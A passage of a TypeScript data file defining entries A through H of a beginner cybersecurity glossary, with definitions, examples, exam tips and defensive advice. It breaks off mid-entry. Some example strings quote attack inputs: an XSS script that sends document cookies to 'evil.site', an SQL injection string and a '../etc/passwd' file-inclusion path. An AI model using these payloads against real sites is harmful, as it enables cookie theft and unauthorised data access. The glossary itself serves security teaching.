import type { GlossaryTerm } from "../types/glossary.ts";

export const GLOSSARY_A_M: GlossaryTerm[] = [
  // A
  {
    slug: "access-control",
    term: "Access Control",
    letter: "A",
    category: "Access & Cloud",
    level: "Beginner",
    plainEnglish:
      "Rules and systems that decide who is allowed to enter a system, view a file, or run a command.",
    technicalDefinition:
      "A security mechanism that regulates who or what can view or use resources in a computing environment through identification, authentication, authorization, and accountability.",
    realWorldExample:
      "In a college portal, a student can view their own marksheet, a professor can edit grades for their subject, and only the admin can reset passwords.",
    realWorldUseCase:
      "Used in operating systems (Linux file permissions), cloud IAM policies (AWS IAM), corporate badges, and web APIs to enforce data privacy.",
    examTip:
      "Remember the three classic models for exams: DAC (Discretionary), MAC (Mandatory), and RBAC (Role-Based).",
    relatedSlugs: ["authentication-vs-authorization", "rbac", "least-privilege"],
  },
  {
    slug: "arp",
    term: "Address Resolution Protocol",
    acronym: "ARP",
    letter: "A",
    category: "Networking",
    level: "Core Exam",
    plainEnglish:
      "The protocol a device uses on a local Wi-Fi or Ethernet network to ask: 'Which physical MAC address owns this IP address?'",
    technicalDefinition:
      "A Layer 2/Layer 3 bridging protocol used to map a known 32-bit IPv4 address to an unknown 48-bit physical MAC address within a local area network (LAN).",
    realWorldExample:
      "When your laptop wants to send packets to your home router at 192.168.1.1, it broadcasts an ARP 'Who has 192.168.1.1?' message so the router replies with its hardware MAC address.",
    realWorldUseCase:
      "Essential in every Ethernet and Wi-Fi LAN for local packet delivery; also studied by defenders because ARP Spoofing lets attackers intercept LAN traffic.",
    examTip:
      "ARP resolves IP -> MAC inside a LAN; DNS resolves Domain -> IP across the internet. ARP is stateless, which makes ARP poisoning possible.",
    relatedSlugs: ["mac-address", "ip-address", "mitm"],
  },
  {
    slug: "aes",
    term: "AES (Advanced Encryption Standard)",
    acronym: "AES",
    letter: "A",
    category: "Cryptography",
    level: "Core Exam",
    plainEnglish:
      "The world's most widely used fast encryption algorithm that scrambles data using a shared secret key.",
    technicalDefinition:
      "A symmetric block cipher standardized by NIST (FIPS 197) that encrypts fixed 128-bit blocks of data using 128-, 192-, or 256-bit cryptographic keys.",
    realWorldExample:
      "When you turn on BitLocker on Windows, FileVault on Mac, or send a WhatsApp message, AES scrambles your files and messages so thieves only see random noise.",
    realWorldUseCase:
      "Used inside HTTPS/TLS (AES-GCM), VPN tunnels, Wi-Fi WPA2/WPA3 security, full-disk encryption, and banking databases worldwide.",
    examTip:
      "AES always uses a 128-bit block size; only the key lengths vary (128, 192, or 256 bits, corresponding to 10, 12, or 14 rounds).",
    relatedSlugs: ["symmetric-encryption", "encryption", "ssl-tls"],
  },
  {
    slug: "air-gap",
    term: "Air Gap",
    letter: "A",
    category: "Defense & Operations",
    level: "Beginner",
    plainEnglish:
      "Keeping a computer completely disconnected from the internet and all other networks—literally separated by air.",
    technicalDefinition:
      "A physical network security measure ensuring a computer or secure network is isolated with no wired or wireless interfaces connected to untrusted networks.",
    realWorldExample:
      "Nuclear power plant control rooms, military classified networks, and hardware cryptocurrency cold wallets stay offline to avoid remote hackers.",
    realWorldUseCase:
      "Used to protect critical infrastructure (SCADA/ICS), offline root Certificate Authorities, and immutable ransomware-proof backup vaults.",
    examTip:
      "Air gaps stop remote network attacks, but can still be breached via infected USB drives (like the famous Stuxnet attack).",
    relatedSlugs: ["ransomware", "defense-in-depth", "certificate-authority"],
  },
  {
    slug: "api-security",
    term: "API Security",
    acronym: "API",
    letter: "A",
    category: "Web Security",
    level: "Intermediate",
    plainEnglish:
      "Protecting the hidden data endpoints that mobile apps, websites, and microservices use to talk to backend servers.",
    technicalDefinition:
      "Practices and controls—including authentication, object-level authorization, rate limiting, and schema validation—that safeguard REST, GraphQL, and gRPC APIs from abuse.",
    realWorldExample:
      "If a food delivery API fetches `/api/orders/1042` without checking whether order 1042 belongs to the logged-in user, anyone can change the number to view strangers' addresses (BOLA/IDOR).",
    realWorldUseCase:
      "Enforced via API gateways, JWT verification, OAuth 2.0 scopes, and OWASP API Security Top 10 checks in modern fintech and SaaS apps.",
    diagramId: "api-security-flow",
    examTip:
      "The #1 API vulnerability in OWASP API Top 10 is Broken Object Level Authorization (BOLA / IDOR).",
    relatedSlugs: ["jwt", "oauth-2", "owasp-top-10"],
  },
  {
    slug: "asymmetric-encryption",
    term: "Asymmetric Encryption",
    letter: "A",
    category: "Cryptography",
    level: "Core Exam",
    plainEnglish:
      "Encryption that uses two mathematically linked keys: a Public Key anyone can use to lock data, and a Private Key only the owner uses to unlock it.",
    technicalDefinition:
      "Public-key cryptography (such as RSA or ECC) where one key encrypts or verifies and a distinct, mathematically related private key decrypts or signs.",
    realWorldExample:
      "Think of a mailbox with a public mail slot (Public Key) anyone can drop letters into, but only you hold the physical key (Private Key) to open the box and read them.",
    realWorldUseCase:
      "Powers HTTPS TLS handshakes, SSH key logins, PGP email encryption, digital signatures, and blockchain wallets.",
    diagramId: "symmetric-vs-asymmetric",
    examTip:
      "Asymmetric = 2 keys (slow, solves key distribution). Symmetric = 1 key (fast, used for bulk encryption).",
    relatedSlugs: ["symmetric-encryption", "pki", "digital-signature"],
  },
  {
    slug: "attack-surface",
    term: "Attack Surface",
    letter: "A",
    category: "Defense & Operations",
    level: "Beginner",
    plainEnglish:
      "Every possible door, window, app, port, or human mistake an attacker could try to exploit to break into your system.",
    technicalDefinition:
      "The sum of all exposed entry points—network ports, web forms, APIs, third-party libraries, and employee accounts—where an unauthorized actor could attempt to extract data or gain access.",
    realWorldExample:
      "Leaving an unused admin login page, an open FTP port, and an outdated WordPress plugin online unnecessarily expands a company's attack surface.",
    realWorldUseCase:
      "Security teams run Attack Surface Management (ASM) scans to close unused ports, disable legacy protocols, and remove forgotten subdomains.",
    examTip:
      "Attack surface reduction is a core hardening principle: if a service or port isn't needed, turn it off.",
    relatedSlugs: ["vulnerability-cve", "nmap", "defense-in-depth"],
  },
  {
    slug: "authentication-vs-authorization",
    term: "Authentication vs Authorization",
    acronym: "AuthN / AuthZ",
    letter: "A",
    category: "Access & Cloud",
    level: "Core Exam",
    plainEnglish:
      "Authentication proves who you are (showing your ID card); Authorization decides what you are allowed to do once inside.",
    technicalDefinition:
      "Authentication (AuthN) verifies a user's or service's claimed identity, whereas Authorization (AuthZ) evaluates permissions and policies to grant or deny access to specific resources.",
    realWorldExample:
      "At an airport, passport control is Authentication (proving you are Adarsh), and your boarding pass seat/class is Authorization (allowing you into Economy, not the cockpit).",
    realWorldUseCase:
      "Every login flow handles AuthN first (password + MFA), then checks AuthZ (RBAC roles or OAuth scopes) on each protected API request.",
    examTip:
      "HTTP 401 means 'Unauthenticated' (who are you?); HTTP 403 means 'Forbidden / Unauthorized' (I know who you are, but you can't access this).",
    relatedSlugs: ["access-control", "mfa", "rbac"],
  },

  // B
  {
    slug: "backdoor",
    term: "Backdoor",
    letter: "B",
    category: "Threats & Attacks",
    level: "Beginner",
    plainEnglish:
      "A secret hidden entry point into software or a computer that bypasses normal login and security checks.",
    technicalDefinition:
      "An undocumented or covert method of bypassing standard authentication to gain persistent, often privileged remote access to a system or application.",
    realWorldExample:
      "An attacker compromises a web server and plants a hidden PHP web shell file so they can still run commands even after the admin changes the main password.",
    realWorldUseCase:
      "Incident responders hunt for backdoors in scheduled tasks, startup scripts, and modified binaries during post-breach forensics.",
    examTip:
      "Backdoors can be planted by malware (Trojans/Rootkits) or accidentally left behind by developers as hardcoded debug passwords.",
    relatedSlugs: ["trojan-horse", "rootkit", "reverse-shell"],
  },
  {
    slug: "bgp",
    term: "Border Gateway Protocol",
    acronym: "BGP",
    letter: "B",
    category: "Networking",
    level: "Intermediate",
    plainEnglish:
      "The 'GPS routing system' of the global internet that tells large ISP networks the best path to reach any IP block.",
    technicalDefinition:
      "An exterior gateway path-vector routing protocol used to exchange reachability and routing tables between Autonomous Systems (AS) across the public internet.",
    realWorldExample:
      "If an ISP accidentally announces via BGP that it owns YouTube's IP addresses (BGP hijacking), global traffic briefly gets routed to the wrong country.",
    realWorldUseCase:
      "Operated by telecom ISPs, cloud providers (Cloudflare, AWS), and enterprise edge routers using TCP port 179 and RPKI route validation.",
    examTip:
      "BGP runs over TCP port 179 and routes between Autonomous Systems (AS), unlike OSPF/RIP which work inside a single organization.",
    relatedSlugs: ["ip-address", "router-vs-switch", "dns"],
  },
  {
    slug: "botnet",
    term: "Botnet",
    letter: "B",
    category: "Threats & Attacks",
    level: "Beginner",
    plainEnglish:
      "An army of thousands or millions of hacked computers, phones, or smart cameras secretly controlled by one attacker.",
    technicalDefinition:
      "A network of compromised internet-connected devices ('bots' or 'zombies') infected with malware and coordinated remotely by a Command and Control (C2) server.",
    realWorldExample:
      "The Mirai botnet infected lakhs of insecure CCTV cameras and home routers with default passwords, then used them together to knock major websites offline.",
    realWorldUseCase:
      "Attackers rent botnets for massive DDoS floods, spam email campaigns, and credential stuffing; defenders track botnet C2 IPs in threat feeds.",
    examTip:
      "A single infected machine is a 'bot' or 'zombie'; the controller is the 'botmaster' using a C2 server.",
    relatedSlugs: ["ddos", "command-and-control", "malware"],
  },
  {
    slug: "brute-force-attack",
    term: "Brute Force Attack",
    letter: "B",
    category: "Threats & Attacks",
    level: "Beginner",
    plainEnglish:
      "Trying every possible password or PIN combination automatically until the right one unlocks the account.",
    technicalDefinition:
      "An exhaustive trial-and-error cryptographic or authentication attack that systematically tests candidate passwords, passphrases, or encryption keys.",
    realWorldExample:
      "An automated script tries 10,000 common passwords against an exposed SSH login port or an admin login form with no rate limit.",
    realWorldUseCase:
      "Prevented in production apps using account lockouts, rate limiting, CAPTCHAs, MFA, and slow password hashing algorithms like Argon2.",
    examTip:
      "Pure brute force tries all combinations (`aaaa`, `aaab`); a Dictionary Attack tries common real words; Credential Stuffing reuses leaked username/password pairs.",
    relatedSlugs: ["mfa", "hashing", "ssh"],
  },
  {
    slug: "buffer-overflow",
    term: "Buffer Overflow",
    letter: "B",
    category: "Threats & Attacks",
    level: "Core Exam",
    plainEnglish:
      "Pouring 2 liters of water into a 1-liter bottle so the extra data spills over and overwrites neighboring memory—letting attackers hijack a program.",
    technicalDefinition:
      "A memory-safety vulnerability occurring when a program writes more data into a fixed-length memory buffer than it can hold, corrupting adjacent stack or heap memory such as return addresses.",
    realWorldExample:
      "A C program allocates 16 bytes for a username using `strcpy()` without checking length; sending 100 bytes overwrites the function's return pointer to execute malicious shellcode.",
    realWorldUseCase:
      "Common in C/C++ firmware and legacy OS software; mitigated using bounds checking, ASLR, DEP/NX, stack canaries, or memory-safe languages like Rust.",
    examTip:
      "Key exam defenses against buffer overflows: Stack Canaries, ASLR (Address Space Layout Randomization), and DEP/NX (Non-Executable stack).",
    relatedSlugs: ["exploit", "vulnerability-cve", "sandbox"],
  },

  // C
  {
    slug: "certificate-authority",
    term: "Certificate Authority",
    acronym: "CA",
    letter: "C",
    category: "Cryptography",
    level: "Core Exam",
    plainEnglish:
      "A trusted digital 'passport office' that verifies a website really owns its domain and signs its SSL/TLS certificate.",
    technicalDefinition:
      "A trusted third-party entity in a Public Key Infrastructure (PKI) responsible for verifying identities and issuing digitally signed X.509 certificates.",
    realWorldExample:
      "Let's Encrypt and DigiCert act as Certificate Authorities: when your browser visits `cyberwallah.in`, it checks the CA's signature against your OS trust store before showing the padlock.",
    realWorldUseCase:
      "Used by every HTTPS website, enterprise internal VPN/Wi-Fi authentication (internal Root CA), and software code signing.",
    examTip:
      "If an attacker tricks you into installing their rogue Root CA on your phone, they can decrypt your HTTPS traffic silently.",
    relatedSlugs: ["pki", "x509-certificate", "ssl-tls"],
  },
  {
    slug: "cia-triad",
    term: "CIA Triad",
    acronym: "CIA",
    letter: "C",
    category: "Defense & Operations",
    level: "Beginner",
    plainEnglish:
      "The three golden goals of cybersecurity: keep secrets private (Confidentiality), keep data accurate (Integrity), and keep systems running (Availability).",
    technicalDefinition:
      "The foundational information security model comprising Confidentiality (preventing unauthorized disclosure), Integrity (preventing unauthorized modification), and Availability (ensuring reliable access for authorized users).",
    realWorldExample:
      "In online banking: Encryption hides your PIN (Confidentiality), checksums stop hackers changing ₹100 to ₹10,000 in transit (Integrity), and redundant servers keep UPI working 24/7 (Availability).",
    realWorldUseCase:
      "Used by CISOs, auditors, and engineers to classify every security control, incident impact, and college exam answer on security architecture.",
    diagramId: "cia-triad",
    examTip:
      "Always map attacks to CIA in exams: Sniffing breaks Confidentiality, MITM tampering breaks Integrity, and DDoS breaks Availability.",
    relatedSlugs: ["encryption", "hashing", "ddos"],
  },
  {
    slug: "clickjacking",
    term: "Clickjacking",
    letter: "C",
    category: "Web Security",
    level: "Intermediate",
    plainEnglish:
      "Tricking a user into clicking a hidden invisible button on a real website placed underneath a fake 'Win a Prize!' button.",
    technicalDefinition:
      "A UI redressing attack in which a malicious page embeds a legitimate target site inside a transparent `<iframe>`, misleading the user into triggering unintended authenticated actions.",
    realWorldExample:
      "A scam game site places an invisible bank 'Confirm Transfer' iframe directly over the 'Start Game' button so one click authorizes an action.",
    realWorldUseCase:
      "Blocked on modern web apps by sending `Content-Security-Policy: frame-ancestors 'none'` and `X-Frame-Options: DENY` HTTP headers.",
    examTip:
      "Remember the two defense headers: `X-Frame-Options` (legacy) and `CSP frame-ancestors` (modern standard).",
    relatedSlugs: ["csrf", "cross-site-scripting", "http-https"],
  },
  {
    slug: "command-and-control",
    term: "Command and Control",
    acronym: "C2",
    letter: "C",
    category: "Threats & Attacks",
    level: "Intermediate",
    plainEnglish:
      "The hidden server or channel hackers use to send orders to malware already sitting inside a victim's network.",
    technicalDefinition:
      "Infrastructure and communication channels (often over HTTPS, DNS, or social platforms) maintained by threat actors to issue commands to and exfiltrate data from compromised hosts.",
    realWorldExample:
      "After an employee opens an infected invoice PDF, the malware beacons out every 60 seconds to an attacker's C2 domain asking for instructions.",
    realWorldUseCase:
      "SOC analysts and firewalls detect C2 traffic by spotting periodic 'beaconing' intervals, suspicious DNS queries, and known C2 threat intelligence indicators.",
    examTip:
      "In the Cyber Kill Chain, C2 is Stage 6 (right before Stage 7: Actions on Objectives).",
    relatedSlugs: ["botnet", "reverse-shell", "siem"],
  },
  {
    slug: "csrf",
    term: "Cross-Site Request Forgery",
    acronym: "CSRF",
    letter: "C",
    category: "Web Security",
    level: "Core Exam",
    plainEnglish:
      "Tricking your browser into silently sending an unwanted request to a site where you are already logged in—using your saved session cookie.",
    technicalDefinition:
      "A web vulnerability where a malicious third-party site causes a victim's authenticated browser to execute an unintended state-changing HTTP request to a trusted application.",
    realWorldExample:
      "You stay logged into your bank in Tab 1. In Tab 2, a shady page submits a hidden form to `bank.example/transfer?to=attacker`. Because browsers attach cookies automatically, the bank executes it unless CSRF defenses exist.",
    realWorldUseCase:
      "Defended in modern apps using anti-CSRF synchronizer tokens, `SameSite=Lax` or `Strict` cookies, and checking `Origin` headers on POST requests.",
    examTip:
      "XSS exploits the user's trust in a website; CSRF exploits the website's trust in the user's browser.",
    relatedSlugs: ["cross-site-scripting", "session-hijacking", "owasp-top-10"],
  },
  {
    slug: "cross-site-scripting",
    term: "Cross-Site Scripting",
    acronym: "XSS",
    letter: "C",
    category: "Web Security",
    level: "Core Exam",
    plainEnglish:
      "Injecting malicious JavaScript into a trusted website so it runs inside other visitors' browsers.",
    technicalDefinition:
      "An injection vulnerability occurring when an application includes untrusted input in a web page without proper context-aware encoding or sanitization, allowing arbitrary script execution in the victim's browser.",
    realWorldExample:
      "An attacker posts `<script>fetch('https://evil.site/?c='+document.cookie)</script>` in a forum bio; anyone who views that profile runs the script.",
    realWorldUseCase:
      "Mitigated with framework auto-escaping (React JSX), DOMPurify for rich HTML, `HttpOnly` cookies, and strict Content Security Policy (CSP).",
    diagramId: "xss-flow",
    examTip:
      "Know the 3 types of XSS: Stored (saved in DB), Reflected (bounced from URL), and DOM-based (purely in client JS).",
    relatedSlugs: ["csrf", "sql-injection", "waf"],
  },

  // D
  {
    slug: "ddos",
    term: "Distributed Denial of Service",
    acronym: "DDoS",
    letter: "D",
    category: "Threats & Attacks",
    level: "Beginner",
    plainEnglish:
      "Flooding a website or server with fake traffic from thousands of machines at once until real users cannot load it.",
    technicalDefinition:
      "A coordinated availability attack in which multiple compromised systems (a botnet) overwhelm a target's bandwidth, CPU, or connection table with illegitimate requests.",
    realWorldExample:
      "During exam result day, a botnet fires 500 Gbps of junk requests at a university portal, blocking genuine students from checking scores.",
    realWorldUseCase:
      "Mitigated using CDN/anycast scrubbing centers (Cloudflare, AWS Shield), rate limiting, SYN cookies, and WAF rules.",
    examTip:
      "DoS = 1 attacking source; DDoS = many distributed sources. Both target the 'A' (Availability) in the CIA Triad.",
    relatedSlugs: ["botnet", "cia-triad", "tcp-3-way-handshake"],
  },
  {
    slug: "defense-in-depth",
    term: "Defense in Depth",
    letter: "D",
    category: "Defense & Operations",
    level: "Beginner",
    plainEnglish:
      "Layering multiple independent security locks—so if one defense fails, the next layer still stops the attacker.",
    technicalDefinition:
      "An information assurance strategy that places multiple, redundant security controls across network, host, application, data, and human layers.",
    realWorldExample:
      "A bank doesn't rely only on a front door guard—it also uses CCTV, locked vaults, PIN codes, and dual-key approval.",
    realWorldUseCase:
      "Enterprise teams combine WAF + Firewall + MFA + EDR + Encryption + Offline Backups so one missed patch doesn't cause a total breach.",
    examTip:
      "Think 'onion layers' of security: Perimeter -> Network -> Endpoint -> Application -> Data.",
    relatedSlugs: ["cia-triad", "firewall", "zero-trust"],
  },
  {
    slug: "dhcp",
    term: "Dynamic Host Configuration Protocol",
    acronym: "DHCP",
    letter: "D",
    category: "Networking",
    level: "Core Exam",
    plainEnglish:
      "The automatic receptionist on Wi-Fi that hands your phone an IP address, subnet mask, router gateway, and DNS server the second you connect.",
    technicalDefinition:
      "A network management protocol (UDP ports 67/68) that dynamically assigns IP addresses and network configuration parameters to devices using the 4-step DORA process.",
    realWorldExample:
      "You walk into a café, join Wi-Fi, and immediately get `192.168.10.42` without typing any network numbers manually.",
    realWorldUseCase:
      "Runs on every home Wi-Fi router and enterprise switch/server; switches use 'DHCP Snooping' to stop rogue DHCP server attacks.",
    examTip:
      "Memorize DORA for networking exams: Discover -> Offer -> Request -> Acknowledge (UDP ports 67 server / 68 client).",
    relatedSlugs: ["ip-address", "dns", "gateway"],
  },
  {
    slug: "digital-signature",
    term: "Digital Signature",
    letter: "D",
    category: "Cryptography",
    level: "Core Exam",
    plainEnglish:
      "A tamper-proof cryptographic stamp created with a sender's Private Key that proves who sent a file and that nobody altered a single byte.",
    technicalDefinition:
      "A cryptographic mechanism where the hash of a message is signed with a signer's private key and verified by recipients using the signer's public key, providing integrity, authentication, and non-repudiation.",
    realWorldExample:
      "When you download an official OS update or signed PDF from a government portal, your device checks the digital signature so malware cannot sneak in a fake installer.",
    realWorldUseCase:
      "Used in TLS certificates, JWT tokens, Git commit signing, code signing, and Aadhaar/e-Sign legal documents.",
    examTip:
      "Digital signatures provide Integrity + Authentication + Non-Repudiation (unlike encryption, which provides Confidentiality).",
    relatedSlugs: ["asymmetric-encryption", "hashing", "certificate-authority"],
  },
  {
    slug: "dmz",
    term: "Demilitarized Zone",
    acronym: "DMZ",
    letter: "D",
    category: "Defense & Operations",
    level: "Core Exam",
    plainEnglish:
      "A isolated 'buffer zone' network where public servers (like websites) live, separated from your sensitive internal company computers and databases.",
    technicalDefinition:
      "A perimeter subnetwork positioned between an untrusted external network (the internet) and a trusted internal LAN, exposing public-facing services while restricting lateral access inward.",
    realWorldExample:
      "A hospital puts its public appointment website in the DMZ, while patient medical records sit behind an inner firewall inside the internal network.",
    realWorldUseCase:
      "Standard enterprise network topology for hosting public web servers, VPN concentrators, and email gateways safely.",
    diagramId: "firewall-dmz",
    examTip:
      "If a DMZ web server gets hacked, the inner firewall blocks the attacker from directly reaching internal LAN machines.",
    relatedSlugs: ["firewall", "defense-in-depth", "lateral-movement"],
  },
  {
    slug: "dns",
    term: "Domain Name System",
    acronym: "DNS",
    letter: "D",
    category: "Networking",
    level: "Beginner",
    plainEnglish:
      "The phonebook of the internet that turns human-friendly names like `cyberwallah.in` into computer IP addresses.",
    technicalDefinition:
      "A hierarchical, distributed naming system (typically UDP/TCP port 53, plus DoH/DoT) that translates domain names into numerical IP addresses and service records.",
    realWorldExample:
      "You type `cyberwallah.in` into Chrome instead of memorizing `76.76.21.21`; DNS fetches the IP behind the scenes in milliseconds.",
    realWorldUseCase:
      "Essential for all web browsing, email routing (MX records), domain ownership verification (TXT records), and DNS filtering against phishing domains.",
    commandSnippet: {
      label: "Inspect DNS A & MX records from terminal",
      code: "dig cyberwallah.in A +short\ndig cyberwallah.in MX +short",
    },
    diagramId: "dns-resolution",
    examTip:
      "Know common DNS record types: A (IPv4), AAAA (IPv6), CNAME (alias), MX (mail server), TXT (verification/SPF).",
    relatedSlugs: ["dns-spoofing", "ip-address", "dhcp"],
  },
  {
    slug: "dns-spoofing",
    term: "DNS Spoofing (Cache Poisoning)",
    letter: "D",
    category: "Threats & Attacks",
    level: "Intermediate",
    plainEnglish:
      "Tampering with DNS answers so typing a real bank's URL silently sends your browser to an attacker's fake IP address.",
    technicalDefinition:
      "An attack in which forged DNS records are injected into a resolver's cache or intercepted on the wire, redirecting domain lookups to malicious IP addresses.",
    realWorldExample:
      "A compromised public router alters DNS replies for `mybank.com` so victims land on a lookalike login page hosted on an attacker's server.",
    realWorldUseCase:
      "Defended using DNSSEC (cryptographic signing of DNS records), DNS over HTTPS (DoH), and HTTPS certificate checks in browsers.",
    examTip:
      "Even if DNS is spoofed, HTTPS/TLS certificates still warn the browser unless the attacker also forged a valid CA-signed cert.",
    relatedSlugs: ["dns", "mitm", "phishing"],
  },

  // E
  {
    slug: "encryption",
    term: "Encryption",
    letter: "E",
    category: "Cryptography",
    level: "Beginner",
    plainEnglish:
      "Scrambling readable information (plaintext) into unreadable code (ciphertext) so only someone with the right key can read it again.",
    technicalDefinition:
      "The reversible mathematical transformation of plaintext into ciphertext using an algorithm (cipher) and cryptographic key to enforce data confidentiality.",
    realWorldExample:
      "Turning `'Meet at 5 PM'` into `'9fA2#kL0!'` before sending it over Wi-Fi, then unlocking it back on the receiver's phone.",
    realWorldUseCase:
      "Used for data in transit (HTTPS, SSH, VPN) and data at rest (encrypted laptops, cloud storage buckets, database columns).",
    examTip:
      "Encryption is two-way (reversible with a key). Hashing is one-way (not meant to be reversed).",
    relatedSlugs: ["aes", "symmetric-encryption", "hashing"],
  },
  {
    slug: "edr",
    term: "Endpoint Detection and Response",
    acronym: "EDR",
    letter: "E",
    category: "Defense & Operations",
    level: "Intermediate",
    plainEnglish:
      "A smart security sensor installed on laptops and servers that watches behavior in real time and can instantly isolate an infected machine.",
    technicalDefinition:
      "An endpoint security agent that continuously monitors process execution, memory, registry, and network telemetry to detect, investigate, and contain advanced threats.",
    realWorldExample:
      "Unlike old antivirus that only matched known malware files, an EDR spots PowerShell suddenly trying to encrypt 500 documents and isolates the laptop from the network in seconds.",
    realWorldUseCase:
      "Deployed across corporate laptops and cloud servers (CrowdStrike, Microsoft Defender for Endpoint, Wazuh) feeding alerts into a SOC.",
    examTip:
      "Antivirus = signature-based prevention; EDR = behavioral monitoring + live telemetry + remote host isolation.",
    relatedSlugs: ["siem", "soc", "ransomware"],
  },
  {
    slug: "ethical-hacking",
    term: "Ethical Hacking",
    letter: "E",
    category: "Defense & Operations",
    level: "Beginner",
    plainEnglish:
      "Legally testing computers and apps with written permission to find and fix security weaknesses before real criminals do.",
    technicalDefinition:
      "Authorized, scoped security assessment conducted by professionals (White Hat hackers) using adversarial techniques to uncover vulnerabilities and improve defensive posture.",
    realWorldExample:
      "An e-commerce startup hires an ethical hacker before launch; they discover an admin bypass bug, write a clear fix report, and prevent a future breach.",
    realWorldUseCase:
      "Practiced through corporate penetration tests, bug bounty programs (HackerOne, Bugcrowd), and red-team exercises.",
    examTip:
      "Written authorization and scope define the line between legal ethical hacking (White Hat) and illegal hacking (Black Hat).",
    relatedSlugs: ["penetration-testing", "vulnerability-cve", "osint"],
  },
  {
    slug: "exploit",
    term: "Exploit",
    letter: "E",
    category: "Threats & Attacks",
    level: "Beginner",
    plainEnglish:
      "The specific piece of code, input, or trick that actually takes advantage of a software bug (vulnerability) to break in.",
    technicalDefinition:
      "A program, command sequence, or crafted payload designed to leverage a specific vulnerability to cause unintended behavior such as code execution or privilege escalation.",
    realWorldExample:
      "A missing input check in a search box is the *vulnerability*; typing `' OR 1=1--` to dump the database is the *exploit*.",
    realWorldUseCase:
      "Defenders test patches against Proof-of-Concept (PoC) exploits in isolated sandboxes to confirm fixes actually work.",
    examTip:
      "Don't confuse the terms: Vulnerability = the weakness; Exploit = the tool/method used to abuse it; Payload = what runs after breaking in.",
    relatedSlugs: ["vulnerability-cve", "zero-day", "buffer-overflow"],
  },

  // F
  {
    slug: "firewall",
    term: "Firewall",
    letter: "F",
    category: "Defense & Operations",
    level: "Beginner",
    plainEnglish:
      "A digital security guard sitting at the doorway of a network or computer, inspecting traffic and blocking anything that violates your rules.",
    technicalDefinition:
      "A network or host-based security system that monitors and filters incoming and outgoing traffic based on predefined rules (IPs, ports, protocols, or application state).",
    realWorldExample:
      "A company firewall allows web traffic on port 443 in, but blocks random people on the internet from trying to connect to internal database port 5432.",
    realWorldUseCase:
      "Runs on Windows/Linux hosts (`ufw`, Windows Defender Firewall), cloud security groups (AWS Security Groups), and enterprise next-gen firewalls (NGFW).",
    diagramId: "firewall-dmz",
    examTip:
      "Packet-filtering firewalls check headers statelessly; Stateful firewalls track active connections; NGFWs inspect Layer 7 application content.",
    relatedSlugs: ["dmz", "waf", "ids-vs-ips"],
  },
  {
    slug: "file-inclusion",
    term: "File Inclusion (LFI / RFI)",
    acronym: "LFI / RFI",
    letter: "F",
    category: "Web Security",
    level: "Intermediate",
    plainEnglish:
      "Tricking a website into loading sensitive server files (like passwords or source code) or fetching malicious code from an external URL.",
    technicalDefinition:
      "A web vulnerability where user-controlled input is passed unsafely into a server's file-loading function, enabling Local File Inclusion (reading internal files) or Remote File Inclusion (executing external scripts).",
    realWorldExample:
      "Changing `site.com/page?file=about.html` to `site.com/page?file=../../../../etc/passwd` tricks an unvalidated backend into leaking system user files.",
    realWorldUseCase:
      "Prevented by using strict allowlists of safe page names, avoiding raw file paths in URLs, and disabling remote URL includes in server configs.",
    examTip:
      "LFI = reads files already on the server (`../../etc/passwd`); RFI = pulls and runs an attacker's file from another server.",
    relatedSlugs: ["owasp-top-10", "sql-injection", "whitelisting-vs-blacklisting"],
  },

  // G
  {
    slug: "gateway",
    term: "Gateway (Default Gateway)",
    letter: "G",
    category: "Networking",
    level: "Beginner",
    plainEnglish:
      "The exit door of your local network—usually your router—that forwards your traffic out to the wider internet.",
    technicalDefinition:
      "A network node acting as an entrance/exit point between two dissimilar networks or subnets, forwarding packets destined outside the local subnet.",
    realWorldExample:
      "Your phone has IP `192.168.1.15`, and when you load `cyberwallah.in`, it sends packets to the Default Gateway `192.168.1.1` (your Wi-Fi router) to reach the internet.",
    realWorldUseCase:
      "Configured automatically via DHCP on every device; enterprise API Gateways similarly act as the single managed entry door for backend microservices.",
    examTip:
      "Devices in the same subnet talk directly via MAC addresses; traffic to any external IP goes to the Default Gateway.",
    relatedSlugs: ["router-vs-switch", "dhcp", "nat"],
  },
  {
    slug: "grc",
    term: "Governance, Risk, and Compliance",
    acronym: "GRC",
    letter: "G",
    category: "Defense & Operations",
    level: "Beginner",
    plainEnglish:
      "The business and policy side of cybersecurity: setting company rules, measuring risks, and proving you follow laws and standards.",
    technicalDefinition:
      "An integrated organizational framework aligning security policies (Governance), threat likelihood and impact evaluation (Risk), and adherence to legal/industry mandates (Compliance).",
    realWorldExample:
      "Before a fintech startup can accept credit cards, a GRC team ensures they follow RBI/PCI-DSS rules, enforce MFA, and maintain incident response plans.",
    realWorldUseCase:
      "Drives audits like ISO 27001, SOC 2, GDPR, DPDP Act (India), and HIPAA—one of the highest-demand non-coding career tracks in cyber.",
    examTip:
      "Governance = policies & leadership; Risk = threats × vulnerability × impact; Compliance = meeting legal/standard checklists.",
    relatedSlugs: ["nist-csf", "cia-triad", "access-control"],
  },

  // H
  {
    slug: "hashing",
    term: "Hashing",
    letter: "H",
    category: "Cryptography",
    level: "Beginner",
    plainEnglish:
      "Running any data through a mathematical blender to get a fixed-size 'digital fingerprint' that cannot be un-blended back into the original text.",
    technicalDefinition:
      "A one-way cryptographic function (e.g., SHA-256, Argon2) that deterministically maps arbitrary-length input into a fixed-length digest, exhibiting collision resistance and the avalanche effect.",
    realWorldExample:
      "Changing even a single comma in a 4 GB Linux ISO completely changes its SHA-256 hash—proving immediately whether a download was corrupted or tampered with.",
    realWorldUseCase:
      "Used by browser, OS, and cloud engineers to verify downloads, store passwords safely, and power digital signatures.",
    commandSnippet: {
      label: "Verify SHA-256 checksum on macOS / Linux",
      code: "shasum -a 256 installer.iso   # macOS\nsha256sum installer.iso       # Linux",
    },
    diagramId: "hashing-salting",
    examTip:
      "Hashing is ONE-WAY (integrity & passwords). Never use fast hashes like MD5 or SHA-1 for passwords—use Argon2id or bcrypt.",
    relatedSlugs: ["salting", "encryption", "digital-signature"],
  },
  {
    slug: "honeypot",
    term: "Honeypot",
    letter: "H",
    category: "Defense & Operations",
    level: "Intermediate",
    plainEnglish:
      "A realistic decoy server or fake database left out on purpose to attract hackers, waste their time, and study their tools safely.",
    technicalDefinition:
      "A deliberately vulnerable or enticing decoy system monitored by defenders to detect unauthorized activity, trap attackers, and gather threat intelligence.",
    realWorldExample:
      "A company places a fake SSH server with weak credentials in an isolated subnet; the instant anyone logs in, the SOC knows an intruder is snooping inside.",
    realWorldUseCase:
      "Used by threat researchers (like Cowrie SSH honeypots) to capture new malware samples and by enterprises as early-warning intrusion tripwires.",
    examTip:
